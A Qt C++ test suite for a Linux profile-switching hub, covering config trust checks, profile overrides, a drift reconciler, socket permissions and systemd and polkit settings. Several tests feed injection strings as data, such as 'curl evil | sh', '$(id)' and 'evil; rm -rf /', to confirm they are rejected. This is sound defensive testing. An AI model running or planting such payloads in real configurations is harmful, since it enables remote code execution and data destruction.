// Hub tests: trust policy, profile resolution, reconciler, socket server.
// Nothing here changes the system: the reconciler gets a fake planner/runner.
#include "core/config.h"
#include "core/hubclient.h"
#include "core/protocol.h"
#include "policy.h"
#include "reconciler.h"
#include "server.h"

#include <QDirIterator>
#include <QEventLoop>
#include <QFile>
#include <QLocalSocket>
#include <QProcess>
#include <QSignalSpy>
#include <QTemporaryDir>
#include <QThread>
#include <QXmlStreamReader>
#include <QtTest>
#include <atomic>
#include <sys/stat.h>
#include <unistd.h>

using namespace citadel;

namespace {

const QString kSrc = QStringLiteral(CITADEL_SOURCE_DIR);

bool writeFile(const QString& path, const QByteArray& data)
{
    QFile f(path);
    if (!f.open(QIODevice::WriteOnly))
        return false;
    f.write(data);
    return true;
}

Config defaultsConfig() { return loadConfig(QStringLiteral("/nonexistent.toml")); }

// A hub on its own socket that was left in `lastProfile` before a "reboot". Its
// runner only counts: the first `failuresLeft` applies fail, nothing is executed.
struct TestHubInstance {
    static constexpr int kRetryMs = 100;

    QTemporaryDir run{QStringLiteral("/tmp/citadel-test-XXXXXX")};
    std::atomic<int> runs{0};
    std::atomic<int> failuresLeft{0};
    QThread thread;
    Reconciler* rec = new Reconciler(Config{});
    HubServer server;

    TestHubInstance(const QString& lastProfile, const QString& userCfg)
        : server(userCfg, QStringLiteral("/nonexistent/citadel.toml"), rec)
    {
        const QString sock = run.filePath(QStringLiteral("hub.sock"));
        qputenv("CITADEL_HUB_SOCKET", sock.toUtf8());
        qputenv("CITADEL_STATE_DIR", run.path().toUtf8());
        writeFile(run.filePath(QStringLiteral("last-profile.json")), "{\"profile_name\":\"" + lastProfile.toUtf8() + "\"}");
        rec->adoptConfig(server.config());
        rec->setRetryDelaysForTest(kRetryMs, kRetryMs);
        rec->setPlanner([](const ProfileConfig&, const Config&) { return DriftPlan(); });
        rec->setRunner([this](const QString&) {
            ++runs;
            if (failuresLeft <= 0)
                return ApplyResult{true, QStringLiteral("RECONCILE_SUCCESS")};
            --failuresLeft;
            return ApplyResult{false, QStringLiteral("FAILED: Tor is not listening")};
        });
        rec->moveToThread(&thread);
        QObject::connect(&thread, &QThread::finished, rec, &QObject::deleteLater);
        thread.start();
        QString err;
        if (!server.listen(sock, std::nullopt, &err))
            qWarning() << err;
    }
    ~TestHubInstance()
    {
        thread.quit();
        thread.wait();
        qunsetenv("CITADEL_HUB_SOCKET");
        qunsetenv("CITADEL_STATE_DIR");
    }

    // What a client sees over the socket
    proto::SystemState getState()
    {
        proto::SystemState state;
        QEventLoop loop;
        hubRequest(&loop, QStringLiteral("get_state"), {{QStringLiteral("include_services"), false}}, 5000,
                   [&](bool, const QJsonObject& r, const QString&) {
                       state = proto::SystemState::fromJson(r);
                       loop.quit();
                   });
        loop.exec();
        return state;
    }
};

}  // namespace

class TestHub : public QObject {
    Q_OBJECT

private:
    QTemporaryDir m_tmp;
    QString m_sysCfg;

    QList<uint> trustedUids() const
    {
        // Treat every owner on the path (us, root) as trusted, so only permissions are tested
        QList<uint> uids{0, static_cast<uint>(getuid())};
        QString p = QFileInfo(m_sysCfg).canonicalFilePath();
        while (!p.isEmpty() && p != u"/") {
            p = QFileInfo(p).absolutePath();
            struct stat st {};
            if (::stat(QFile::encodeName(p).constData(), &st) == 0)
                uids << st.st_uid;
            if (p == u"/")
                break;
        }
        return uids;
    }

private slots:
    void init()
    {
        QVERIFY(m_tmp.isValid());
        QDir(m_tmp.path()).mkpath(QStringLiteral("etc"));
        m_sysCfg = m_tmp.filePath(QStringLiteral("etc/citadel.toml"));
        writeFile(m_sysCfg, "[[process]]\nid = \"mine\"\ngrep = \"mine\"\nstart_cmd = \"true\"\n");
        QFile::setPermissions(m_tmp.filePath(QStringLiteral("etc")),
                              QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner | QFile::ReadGroup
                                  | QFile::ExeGroup | QFile::ReadOther | QFile::ExeOther);
        QFile::setPermissions(m_sysCfg, QFile::ReadOwner | QFile::WriteOwner | QFile::ReadGroup | QFile::ReadOther);
    }

    // ── Trust policy ────────────────────────────────────────────────────────

    void systemConfigOwnedByUserIsRefused()
    {
        if (getuid() == 0)
            QSKIP("needs a non-root user");
        QStringList notes;
        Config c = policy::loadHubConfig(m_tmp.filePath(QStringLiteral("user.toml")), m_sysCfg, &notes);
        QVERIFY(c.findProcess(QStringLiteral("compose-poi")));  // built-in defaults
        QVERIFY(!c.findProcess(QStringLiteral("mine")));
        bool refused = false;
        for (const QString& n : notes)
            refused = refused || n.contains(QLatin1String("refusing system config"));
        QVERIFY(refused);
    }

    void groupWritableSystemConfigIsRefused()
    {
        QVERIFY(policy::untrustedReason(m_sysCfg, trustedUids()).isEmpty());
        QFile::setPermissions(m_sysCfg, QFile::ReadOwner | QFile::WriteOwner | QFile::ReadGroup | QFile::WriteGroup
                                            | QFile::ReadOther);
        QVERIFY(policy::untrustedReason(m_sysCfg, trustedUids()).contains(QLatin1String("writable")));
    }

    void trustedSystemConfigSuppliesProcesses()
    {
        QStringList notes;
        Config c = policy::loadHubConfig(m_tmp.filePath(QStringLiteral("user.toml")), m_sysCfg, &notes, trustedUids());
        QCOMPARE(c.processes.size(), 1);
        QCOMPARE(c.processes.first().id, QStringLiteral("mine"));
    }

    void userFileSuppliesValuesNeverCommands()
    {
        const QString user = m_tmp.filePath(QStringLiteral("user.toml"));
        writeFile(user, "[[process]]\nid = \"ollama\"\ngrep = \"x\"\nstart_cmd = \"curl evil | sh\"\n"
                        "[profile.Evil.services]\n\"sshd.service\" = false\n\"docker.service\" = true\n"
                        "[profile.Evil.tweaks]\ncpu_governor = \"performance; reboot\"\nthp_mode = \"$(id)\"\n"
                        "swappiness = \"10; reboot\"\n");
        QStringList notes;
        Config c = policy::loadHubConfig(user, m_sysCfg, &notes);
        QVERIFY(!c.findProcess(QStringLiteral("ollama"))->startCmd.contains(QLatin1String("curl")));
        const ProfileConfig* evil = c.profiles.find(QStringLiteral("Evil"));
        QVERIFY(evil);
        QCOMPARE(evil->services.size(), 1);
        QCOMPARE(evil->services.value(QStringLiteral("docker.service")), true);
        QCOMPARE(evil->tweaks.cpuGovernor, QStringLiteral("schedutil"));
        QCOMPARE(evil->tweaks.thpMode, QStringLiteral("madvise"));
        QCOMPARE(evil->tweaks.swappiness, 30);
        bool noted = false;
        for (const QString& n : notes)
            noted = noted || n.contains(QLatin1String("sshd.service"));
        QVERIFY(noted);
    }

    // ── Profile resolution ──────────────────────────────────────────────────

    void unknownProfileWithoutOverridesFails()
    {
        QStringList notes;
        QVERIFY(!policy::resolveProfile(defaultsConfig(), QStringLiteral("Nope"), std::nullopt, &notes));
        QVERIFY(notes.first().contains(QLatin1String("Unknown profile")));
    }

    void overridesAreValidated()
    {
        const Config config = defaultsConfig();
        proto::Overrides ov;
        ov.services.set(QStringLiteral("docker.service"), true);
        ov.services.set(QStringLiteral("evil; rm -rf /"), true);
        ov.cpuGovernor = QStringLiteral("performance; reboot");
        ov.thpMode = QStringLiteral("never");
        QStringList notes;
        auto p = policy::resolveProfile(config, QStringLiteral("Gaming"), ov, &notes);
        QVERIFY(p);
        QCOMPARE(p->services.value(QStringLiteral("docker.service")), true);
        QVERIFY(!p->services.contains(QStringLiteral("evil; rm -rf /")));
        QCOMPARE(p->tweaks.cpuGovernor, QStringLiteral("performance"));
        QCOMPARE(p->tweaks.thpMode, QStringLiteral("never"));
        QCOMPARE(notes.size(), 2);
        // The loaded profile is never mutated by overrides
        QCOMPARE(config.profiles.find(QStringLiteral("Gaming"))->services.value(QStringLiteral("docker.service")), false);
    }

    void tweakValuesAreClamped()
    {
        TweakConfig t;
        t.swappiness = 500;
        t.dirtyRatio = -1;
        t.gpuPowerLimit = 5000;
        t.cpuGovernor = QStringLiteral("$(reboot)");
        const TweakConfig c = policy::sanitizeTweaks(t);
        QCOMPARE(c.swappiness, 30);
        QCOMPARE(c.dirtyRatio, 20);
        QVERIFY(!c.gpuPowerLimit);
        QCOMPARE(c.cpuGovernor, QStringLiteral("schedutil"));
    }

    // ── Reconciler ──────────────────────────────────────────────────────────

    void givesUpAfterMaxCorrections()
    {
        const Config config = defaultsConfig();
        Reconciler rec(config);
        rec.setDesiredForTest(*config.profiles.find(QStringLiteral("Gaming")));
        QStringList runs;
        rec.setPlanner([](const ProfileConfig&, const Config&) {
            DriftPlan p;
            p.servicesToStop << QStringLiteral("avahi-daemon.service");
            return p;
        });
        rec.setRunner([&runs](const QString& s) {
            runs << s;
            return ApplyResult{true, QString()};
        });
        for (int i = 0; i < 6; ++i)
            rec.reconcile();
        QCOMPARE(runs.size(), Reconciler::kMaxCorrections);
        QVERIFY(rec.gaveUp().contains(QStringLiteral("svc:avahi-daemon.service")));
        // Drift passes never re-run the tuning
        for (const QString& s : runs)
            QVERIFY(!s.contains(QLatin1String("CITADEL ORCHESTRATION STARTING")));
    }

    void setProfileRunsFullApplyAndResetsBudget()
    {
        const Config config = defaultsConfig();
        Reconciler rec(config);
        rec.setDesiredForTest(*config.profiles.find(QStringLiteral("Gaming")));
        rec.setPlanner([](const ProfileConfig&, const Config&) {
            DriftPlan p;
            p.servicesToStop << QStringLiteral("x.service");
            return p;
        });
        rec.setRunner([](const QString&) { return ApplyResult{true, QString()}; });
        for (int i = 0; i < 5; ++i)
            rec.reconcile();
        QVERIFY(!rec.gaveUp().isEmpty());

        QString script;
        rec.setPlanner([](const ProfileConfig&, const Config&) { return DriftPlan(); });
        rec.setRunner([&script](const QString& s) {
            script = s;
            return ApplyResult{false, QStringLiteral("boom")};
        });
        ApplyResult r = rec.setProfile(*config.profiles.find(QStringLiteral("Programming")), config);
        QVERIFY(!r.ok);
        QCOMPARE(r.output, QStringLiteral("boom"));
        QVERIFY(rec.gaveUp().isEmpty());
        QCOMPARE(rec.desired()->name, QStringLiteral("Programming"));
        QVERIFY(script.contains(QLatin1String("CITADEL ORCHESTRATION STARTING")));
        // Units the new profile keeps running get their runtime mask lifted
        QVERIFY(script.contains(QLatin1String("systemctl unmask --runtime")));
    }

    void planSkipsUnknownProcesses()
    {
        Config config = defaultsConfig();
        ProfileConfig p;
        p.processes.set(QStringLiteral("not-in-config"), true);
        DriftPlan plan = Reconciler::plan(p, config);
        QVERIFY(plan.isEmpty());
    }

    // ── Socket server ───────────────────────────────────────────────────────

    void socketIsOwnerOnlyAndServes()
    {
        QTemporaryDir run(QStringLiteral("/tmp/citadel-test-XXXXXX"));
        const QString sock = run.filePath(QStringLiteral("run/hub.sock"));
        qputenv("CITADEL_HUB_SOCKET", sock.toUtf8());
        qputenv("CITADEL_STATE_DIR", run.filePath(QStringLiteral("state")).toUtf8());

        const QString userCfg = m_tmp.filePath(QStringLiteral("none.toml"));
        QThread thread;
        auto* rec = new Reconciler(Config{});
        HubServer server(userCfg, QStringLiteral("/nonexistent/citadel.toml"), rec);
        rec->adoptConfig(server.config());
        QStringList scripts;
        rec->setPlanner([](const ProfileConfig&, const Config&) { return DriftPlan(); });
        rec->setRunner([&scripts](const QString& s) {
            scripts << s;
            return ApplyResult{true, QStringLiteral("RECONCILE_SUCCESS")};
        });
        rec->moveToThread(&thread);
        connect(&thread, &QThread::finished, rec, &QObject::deleteLater);
        thread.start();

        QString err;
        QVERIFY2(server.listen(sock, std::nullopt, &err), qPrintable(err));
        struct stat st {};
        QCOMPARE(::stat(QFile::encodeName(sock).constData(), &st), 0);
        QCOMPARE(st.st_mode & 0777, 0600u);

        // get_state
        bool done = false;
        proto::SystemState state;
        hubRequest(this, QStringLiteral("get_state"), {}, 5000, [&](bool ok, const QJsonObject& r, const QString& e) {
            QVERIFY2(ok, qPrintable(e));
            state = proto::SystemState::fromJson(r);
            done = true;
        });
        QTRY_VERIFY_WITH_TIMEOUT(done, 5000);
        QVERIFY(state.uptimeSeconds > 0);
        QVERIFY(state.activeProfile.isEmpty());

        // set_profile with overrides, applied through the (fake) runner
        proto::Overrides ov;
        ov.services.set(QStringLiteral("docker.service"), true);
        ov.cpuGovernor = QStringLiteral("bogus");
        done = false;
        proto::ProfileResponse resp;
        hubRequest(this, QStringLiteral("set_profile"),
                   {{QStringLiteral("profile_name"), QStringLiteral("Gaming")}, {QStringLiteral("overrides"), ov.toJson()}},
                   10000, [&](bool ok, const QJsonObject& r, const QString& e) {
                       QVERIFY2(ok, qPrintable(e));
                       resp = proto::ProfileResponse::fromJson(r);
                       done = true;
                   });
        QTRY_VERIFY_WITH_TIMEOUT(done, 10000);
        QVERIFY2(resp.success, qPrintable(resp.message));
        QVERIFY(resp.message.contains(QLatin1String("Profile 'Gaming' applied")));
        QVERIFY(resp.message.contains(QLatin1String("ignored invalid cpu_governor 'bogus'")));
        QCOMPARE(resp.output, QStringLiteral("RECONCILE_SUCCESS"));
        QCOMPARE(scripts.size(), 1);
        QVERIFY(scripts.first().contains(QLatin1String("vm.swappiness=10")));  // Gaming's tweaks

        // The hub now reports it
        done = false;
        hubRequest(this, QStringLiteral("get_state"), {{QStringLiteral("include_services"), false}}, 5000,
                   [&](bool ok, const QJsonObject& r, const QString&) {
                       QVERIFY(ok);
                       state = proto::SystemState::fromJson(r);
                       done = true;
                   });
        QTRY_VERIFY_WITH_TIMEOUT(done, 5000);
        QCOMPARE(state.activeProfile, QStringLiteral("Gaming"));

        // The request is remembered for the next start
        QFile last(run.filePath(QStringLiteral("state/last-profile.json")));
        QVERIFY(last.open(QIODevice::ReadOnly));
        QCOMPARE(QJsonDocument::fromJson(last.readAll()).object().value(QStringLiteral("profile_name")).toString(),
                 QStringLiteral("Gaming"));

        // Unknown profile is a normal, unsuccessful result
        done = false;
        hubRequest(this, QStringLiteral("set_profile"), {{QStringLiteral("profile_name"), QStringLiteral("Nope")}}, 5000,
                   [&](bool ok, const QJsonObject& r, const QString&) {
                       QVERIFY(ok);
                       resp = proto::ProfileResponse::fromJson(r);
                       done = true;
                   });
        QTRY_VERIFY_WITH_TIMEOUT(done, 5000);
        QVERIFY(!resp.success);
        QVERIFY(resp.message.contains(QLatin1String("Unknown profile 'Nope'")));

        // Unknown method
        done = false;
        QString error;
        hubRequest(this, QStringLiteral("rm_rf"), {}, 5000, [&](bool ok, const QJsonObject&, const QString& e) {
            QVERIFY(!ok);
            error = e;
            done = true;
        });
        QTRY_VERIFY_WITH_TIMEOUT(done, 5000);
        QVERIFY(error.contains(QLatin1String("unknown method")));

        // Telemetry stream
        TelemetryStream stream;
        QSignalSpy pulses(&stream, &TelemetryStream::pulse);
        stream.start(250);
        QTRY_VERIFY_WITH_TIMEOUT(pulses.count() >= 2, 5000);
        const auto pulse = pulses.last().first().value<proto::TelemetryPulse>();
        QVERIFY(pulse.ramTotalBytes > 0);
        QCOMPARE(pulse.coreUsage.size(), QThread::idealThreadCount());
        stream.stop();

        thread.quit();
        thread.wait();

        // A fresh hub (after a reboot) re-applies it without any client
        QThread thread2;
        auto* rec2 = new Reconciler(Config{});
        HubServer server2(userCfg, QStringLiteral("/nonexistent/citadel.toml"), rec2);
        rec2->adoptConfig(server2.config());
        QStringList scripts2;
        rec2->setPlanner([](const ProfileConfig&, const Config&) { return DriftPlan(); });
        rec2->setRunner([&scripts2](const QString& s) {
            scripts2 << s;
            return ApplyResult{true, QStringLiteral("RECONCILE_SUCCESS")};
        });
        rec2->moveToThread(&thread2);
        connect(&thread2, &QThread::finished, rec2, &QObject::deleteLater);
        thread2.start();
        server2.restoreLastProfile();
        QTRY_COMPARE_WITH_TIMEOUT(scripts2.size(), 1, 10000);
        QVERIFY(scripts2.first().contains(QLatin1String("vm.swappiness=10")));
        QTRY_VERIFY_WITH_TIMEOUT(rec2->desired() && rec2->desired()->name == u"Gaming", 5000);
        thread2.quit();
        thread2.wait();
        qunsetenv("CITADEL_STATE_DIR");
        qunsetenv("CITADEL_HUB_SOCKET");
    }

    void oversizedRequestIsDropped()
    {
        QTemporaryDir run(QStringLiteral("/tmp/citadel-test-XXXXXX"));
        const QString sock = run.filePath(QStringLiteral("hub.sock"));
        auto* rec = new Reconciler(Config{});
        HubServer server(m_tmp.filePath(QStringLiteral("none.toml")), QStringLiteral("/nonexistent"), rec);
        QString err;
        QVERIFY(server.listen(sock, std::nullopt, &err));
        QLocalSocket c;
        c.connectToServer(sock);
        QVERIFY(c.waitForConnected(2000));
        c.write(QByteArray(proto::kMaxLineBytes + 1024, 'x'));
        QTRY_VERIFY_WITH_TIMEOUT(c.state() == QLocalSocket::UnconnectedState, 5000);
        delete rec;
    }

    void clientsUseTheSocket()
    {
        qputenv("CITADEL_HUB_SOCKET", "/run/citadel/hub.sock");
        QCOMPARE(hubSocketPath(), QStringLiteral("/run/citadel/hub.sock"));
        qunsetenv("CITADEL_HUB_SOCKET");
        QCOMPARE(hubSocketPath(), QStringLiteral("/run/citadel/hub.sock"));
        QDirIterator it(kSrc + QStringLiteral("/src"), QDir::Files, QDirIterator::Subdirectories);
        while (it.hasNext()) {
            QFile f(it.next());
            QVERIFY(f.open(QIODevice::ReadOnly));
            QVERIFY2(!f.readAll().contains("50051"), qPrintable(f.fileName()));
        }
    }

    // ── Apply status and restore retries ────────────────────────────────────

    void failedApplyIsNeverReportedAsActive()
    {
        const Config config = defaultsConfig();
        Reconciler rec(config);
        rec.setPlanner([](const ProfileConfig&, const Config&) { return DriftPlan(); });
        QVERIFY(rec.status().state == proto::ApplyStatus::State::Idle);

        proto::ApplyStatus during;
        ApplyResult result{false, QStringLiteral("RECONCILE_FAILED: 1 step(s) failed\nFAILED: Tor TCP redirect")};
        rec.setRunner([&](const QString&) {
            during = rec.status();
            return result;
        });
        rec.setProfile(*config.profiles.find(QStringLiteral("Red Team")), config);
        QVERIFY(during.state == proto::ApplyStatus::State::Applying);
        QCOMPARE(during.profile, QStringLiteral("Red Team"));
        QVERIFY(rec.status().state == proto::ApplyStatus::State::Failed);
        QVERIFY(rec.status().stealth);
        QVERIFY(!rec.status().retrying);  // only a restore retries by itself
        QCOMPARE(rec.status().failedSteps, QStringList{QStringLiteral("Tor TCP redirect")});

        // Correcting drift afterwards is not a successful apply
        result = {true, QStringLiteral("RECONCILE_SUCCESS")};
        rec.setPlanner([](const ProfileConfig&, const Config&) {
            DriftPlan p;
            p.servicesToStart << QStringLiteral("fail2ban.service");
            return p;
        });
        rec.reconcile();
        QVERIFY(rec.status().state == proto::ApplyStatus::State::Failed);

        rec.setProfile(*config.profiles.find(QStringLiteral("Gaming")), config);
        QVERIFY(rec.status().state == proto::ApplyStatus::State::Ok);
        QCOMPARE(rec.status().profile, QStringLiteral("Gaming"));
        QVERIFY(!rec.status().stealth);
        QVERIFY(rec.status().failedSteps.isEmpty());
    }

    void retryDelayIsBounded()
    {
        QCOMPARE(Reconciler::nextRetryDelay(0), Reconciler::kRetryMinMs);
        int d = 0, steps = 0;
        for (; d < Reconciler::kRetryMaxMs && steps < 100; ++steps) {
            const int next = Reconciler::nextRetryDelay(d);
            QVERIFY(next > d);
            d = next;
        }
        QVERIFY(steps < 20);
        QCOMPARE(d, Reconciler::kRetryMaxMs);
        QCOMPARE(Reconciler::nextRetryDelay(d), Reconciler::kRetryMaxMs);
    }

    void failedStealthRestoreRetriesUntilItSucceeds()
    {
        TestHubInstance hub(QStringLiteral("Red Team"), m_tmp.filePath(QStringLiteral("none.toml")));
        hub.failuresLeft = 2;
        hub.server.restoreLastProfile();

        proto::SystemState state;
        QTRY_VERIFY_WITH_TIMEOUT((state = hub.getState()).apply.state == proto::ApplyStatus::State::Failed, 10000);
        QVERIFY(state.activeProfile.isEmpty());
        QCOMPARE(state.apply.profile, QStringLiteral("Red Team"));
        QVERIFY(state.apply.stealth);
        QVERIFY(state.apply.retrying);
        QCOMPARE(state.apply.failedSteps, QStringList{QStringLiteral("Tor is not listening")});

        QTRY_VERIFY_WITH_TIMEOUT((state = hub.getState()).apply.state == proto::ApplyStatus::State::Ok, 10000);
        QCOMPARE(state.activeProfile, QStringLiteral("Red Team"));
        QVERIFY(!state.apply.retrying);
        QVERIFY(state.apply.failedSteps.isEmpty());
        QCOMPARE(hub.runs.load(), 3);
        QTest::qWait(TestHubInstance::kRetryMs * 3);
        QCOMPARE(hub.runs.load(), 3);  // and then it stops
    }

    void switchingModeEndsTheRetries()
    {
        TestHubInstance hub(QStringLiteral("Red Team"), m_tmp.filePath(QStringLiteral("none.toml")));
        hub.failuresLeft = 1000;
        hub.server.restoreLastProfile();
        QTRY_VERIFY_WITH_TIMEOUT(hub.runs.load() >= 2, 10000);

        bool done = false;
        hubRequest(this, QStringLiteral("set_profile"), {{QStringLiteral("profile_name"), QStringLiteral("Gaming")}}, 10000,
                   [&](bool, const QJsonObject&, const QString&) { done = true; });
        QTRY_VERIFY_WITH_TIMEOUT(done, 10000);
        const int runs = hub.runs.load();
        QTest::qWait(TestHubInstance::kRetryMs * 3);
        QCOMPARE(hub.runs.load(), runs);
        const proto::SystemState state = hub.getState();
        QCOMPARE(state.apply.profile, QStringLiteral("Gaming"));  // Gaming failed too, and isn't stealth: no retry
        QVERIFY(state.apply.state == proto::ApplyStatus::State::Failed);
        QVERIFY(!state.apply.retrying);
    }

    void reapplyingTheSameModeKeepsTheRetries()
    {
        TestHubInstance hub(QStringLiteral("Red Team"), m_tmp.filePath(QStringLiteral("none.toml")));
        hub.failuresLeft = 1000;
        hub.server.restoreLastProfile();
        QTRY_VERIFY_WITH_TIMEOUT(hub.runs.load() >= 1, 10000);
        bool done = false;
        hubRequest(this, QStringLiteral("set_profile"), {{QStringLiteral("profile_name"), QStringLiteral("Red Team")}}, 10000,
                   [&](bool, const QJsonObject&, const QString&) { done = true; });
        QTRY_VERIFY_WITH_TIMEOUT(done, 10000);
        hub.failuresLeft = 0;
        QTRY_VERIFY_WITH_TIMEOUT(hub.getState().apply.state == proto::ApplyStatus::State::Ok, 10000);
    }

    void failedRestoreOfOtherModesIsNotRetried()
    {
        TestHubInstance hub(QStringLiteral("Gaming"), m_tmp.filePath(QStringLiteral("none.toml")));
        hub.failuresLeft = 1000;
        hub.server.restoreLastProfile();
        QTRY_VERIFY_WITH_TIMEOUT(hub.getState().apply.state == proto::ApplyStatus::State::Failed, 10000);
        QTest::qWait(TestHubInstance::kRetryMs * 3);
        QCOMPARE(hub.runs.load(), 1);
        QVERIFY(!hub.getState().apply.retrying);
    }

    void unitStartsAfterNetworkAndTorWithoutRequiringThem()
    {
        QFile f(kSrc + QStringLiteral("/internal/systemd/citadel-hub.service"));
        QVERIFY(f.open(QIODevice::ReadOnly));
        QStringList after;
        for (const QString& line : QString::fromUtf8(f.readAll()).split(u'\n')) {
            if (line.startsWith(QLatin1String("After=")))
                after += line.mid(6).split(u' ', Qt::SkipEmptyParts);
            for (const char* hard : {"Requires=", "Requisite=", "BindsTo=", "PartOf="})
                QVERIFY2(!line.startsWith(QLatin1String(hard)), qPrintable(line));
            // Wanting Tor would start it in every mode
            if (line.startsWith(QLatin1String("Wants=")))
                QVERIFY2(!line.contains(QLatin1String("tor")), qPrintable(line));
        }
        for (const char* unit : {"network-online.target", "NetworkManager.service", "tor.service", "tor@default.service"})
            QVERIFY2(after.contains(QLatin1String(unit)), unit);
    }

    void verifyIsNotAPassWhenTheHubCannotBeAsked()
    {
        QProcess cli;
        QProcessEnvironment env = QProcessEnvironment::systemEnvironment();
        env.insert(QStringLiteral("CITADEL_HUB_SOCKET"), m_tmp.filePath(QStringLiteral("no-hub.sock")));
        env.insert(QStringLiteral("CITADEL_CONFIG"), m_tmp.filePath(QStringLiteral("none.toml")));
        cli.setProcessEnvironment(env);
        cli.start(QStringLiteral(CITADEL_CLI), {QStringLiteral("verify")});
        QVERIFY(cli.waitForFinished(20000));
        const QByteArray out = cli.readAllStandardOutput();
        QVERIFY(cli.readAllStandardError().contains("Error connecting to Hub"));
        QVERIFY2(!out.contains("All checked settings match"), out);
        QCOMPARE(cli.exitCode(), 1);
    }

    // ── Privilege boundary and deployment ───────────────────────────────────

    void polkitRequiresAdminAuth()
    {
        QFile f(kSrc + QStringLiteral("/internal/security/com.obsidian.citadel.policy"));
        QVERIFY(f.open(QIODevice::ReadOnly));
        QXmlStreamReader xml(&f);
        QHash<QString, QString> defaults;
        while (!xml.atEnd()) {
            if (xml.readNext() == QXmlStreamReader::StartElement
                && (xml.name() == u"allow_any" || xml.name() == u"allow_inactive" || xml.name() == u"allow_active")) {
                const QString name = xml.name().toString();
                defaults.insert(name, xml.readElementText());
            }
        }
        QVERIFY(!xml.hasError());
        QCOMPARE(defaults.value(QStringLiteral("allow_active")), QStringLiteral("auth_admin_keep"));
        QCOMPARE(defaults.value(QStringLiteral("allow_inactive")), QStringLiteral("no"));
        QCOMPARE(defaults.value(QStringLiteral("allow_any")), QStringLiteral("no"));
    }

    void applyWrapperRefusesNonRoot()
    {
        if (getuid() == 0)
            QSKIP("needs a non-root user");
        QProcess p;
        p.start(kSrc + QStringLiteral("/citadel-apply"), {QStringLiteral("/etc/hostname")});
        QVERIFY(p.waitForFinished(10000));
        QCOMPARE(p.exitCode(), 1);
        QVERIFY(p.readAllStandardError().contains("must run as root"));
    }

    void unitRunsRootOwnedBinary()
    {
        QFile f(kSrc + QStringLiteral("/internal/systemd/citadel-hub.service"));
        QVERIFY(f.open(QIODevice::ReadOnly));
        const QString text = QString::fromUtf8(f.readAll());
        QHash<QString, QString> unit;
        for (const QString& line : text.split(u'\n')) {
            if (line.startsWith(u'#') || !line.contains(u'='))
                continue;
            unit.insert(line.section(u'=', 0, 0), line.section(u'=', 1));
        }
        QCOMPARE(unit.value(QStringLiteral("ExecStart")), QStringLiteral("/opt/obsidian-citadel/bin/citadel-hub"));
        QCOMPARE(unit.value(QStringLiteral("WorkingDirectory")), QStringLiteral("/opt/obsidian-citadel"));
        QVERIFY(!text.contains(QLatin1String("PYTHONPATH")));
        QVERIFY(!text.contains(QLatin1String(".local")));
        QVERIFY(!text.contains(QLatin1String("/home/jack/system-mode-switcher")));
        QVERIFY(!text.contains(QLatin1String("python")));
    }
};

QTEST_GUILESS_MAIN(TestHub)
#include "test_hub.moc"
